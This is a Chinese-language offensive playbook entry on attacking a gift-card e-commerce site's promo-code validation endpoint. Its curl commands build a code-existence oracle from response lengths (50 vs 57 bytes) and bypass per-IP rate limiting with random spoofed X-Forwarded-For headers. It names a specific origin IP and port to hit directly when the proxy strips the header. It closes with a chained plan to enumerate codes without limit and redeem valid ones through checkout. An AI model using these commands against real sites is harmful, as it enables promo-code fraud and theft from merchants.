# 优惠码校验接口：XFF 频控绕过 + 码存在性 oracle（RefillArena 类自研电商）

## 前置条件
- 目标为 Next.js + NextAuth + MongoDB 的自研礼品卡/虚拟商品电商，存在 `POST /api/promo-codes/validate`。
- 零账号、零 Cookie、零 Authorization（该接口本身无鉴权）。
- **必须直连**：`curl --noproxy '*'` 或 `requests.Session(trust_env=False)`；走代理会改写 XFF、改变响应形态。
- 已知源站 IP 时同时测 443 与源站端口（本例源站 Next.js 直听 `3.229.79.170:3000`；443 由 Caddy 反代，相关原语见 kb#1026）。

## 1. 两态基线（存在性 oracle）
```bash
B=https://<target>
# 空码
curl -sS --noproxy '*' -o /tmp/a -w '%{http_code} %{size_download}\n' -X POST "$B/api/promo-codes/validate" \
  -H 'Content-Type: application/json' \
  -d '{"code":"","orderAmount":1.2,"email":"probe@example.com","cartProducts":[],"gateway":"nowpayments"}'
cat /tmp/a
# → 200 50 {"valid":false,"message":"Promo code is required"}

# 任意非空随机码
curl -sS --noproxy '*' -o /tmp/b -w '%{http_code} %{size_download}\n' -X POST "$B/api/promo-codes/validate" \
  -H 'Content-Type: application/json' \
  -d '{"code":"ABC123XZ","orderAmount":1.2,"email":"probe@example.com","cartProducts":[],"gateway":"nowpayments"}'
cat /tmp/b
# → 200 57 {"valid":false,"message":"Invalid or expired"}
```
判据：空码与任意非空码文案/长度稳定二分（50B vs 57B）⇒ 可做字面量存在性 oracle（有效码应回 `valid:true` 及面额/折扣信息，需现场校准第四态）。

## 2. 确认频控存在且按 IP 计数
同一出口、同一 Session、每次换新随机 code 连续发：
- 前 20 发：`200 / 57B`
- 第 21 发起：`429 / 83B` `{"valid":false,"message":"Too many promo code attempts. Please try again shortly."}`
- 之后同 IP 持续 429。

## 3. 核心绕过：XFF 即桶键
在 429 封禁状态下，仅加一个随机 XFF：
```bash
curl -sS --noproxy '*' -o /tmp/c -w '%{http_code} %{size_download}\n' -X POST "$B/api/promo-codes/validate" \
  -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: 203.0.113.77' \
  -d '{"code":"ABC123XW","orderAmount":1.2,"email":"probe@example.com","cartProducts":[],"gateway":"nowpayments"}'
# → 200 57
```
每发换一个随机公网 XFF 即可无限枚举。若 443 侧 XFF 被清洗，直连源站端口同样成立：
```bash
curl -sS --noproxy '*' -H 'Host: <target>' -H 'X-Forwarded-For: 198.51.100.9' \
  -H 'Content-Type: application/json' \
  -d '{"code":"ABC123XV","orderAmount":0,"email":"probe@example.com","cartProducts":[],"gateway":"nowpayments"}' \
  http://<ORIGIN_IP>:3000/api/promo-codes/validate
# → 200 57
```

## 4. 判据汇总
1. 同 IP 连发约 20 发后 429 且持续 ⇒ 存在按 IP 的窗口频控。
2. 429 状态下加随机 XFF 立即 200 ⇒ 计数器键是客户端可控 XFF，绕过成立。
3. 空码 50B vs 非空码 57B 稳定 ⇒ 存在性 oracle 成立。
4. `GET /api/promo-codes` 等读接口 401/24B ⇒ 无"直接读码"替代路径。

## 5. 常见失败原因
- **走代理**：XFF 被代理重写，桶不切换，仍 429 → 必须直连。
- 站点频控键不是 XFF（按账号/设备/Redis 独立键）：先做"同 IP 约 20 发是否 429"确认有 IP 桶，再试 XFF；无 IP 桶时本条不适用（参考 kb#731 的用户名分桶反例）。
- 服务端只接受合法公网单 IP、拒绝多值/内网/保留地址 → 用随机公网段，不要用 127.0.0.1/10.x/192.168.x。
- 空码与非空码返回同长度 → 只能纯枚举，不能做存在性判定。

## 6. 影响边界
- 频控绕过本身不直接产生业务收益，只是把枚举上限从约 20 次/窗口提到无限。
- 若站点存在有效码或后续上线新码，该接口即零成本字典凭据强度验证通道；本次确认的唯一码已失效时收益为 0，故定 low。
- 组合用法：先由 XFF 绕过把枚举打满配额，再由 50B/57B oracle 过滤命中，最后用 `valid:true` 的码走正常下单流程验证可抵扣。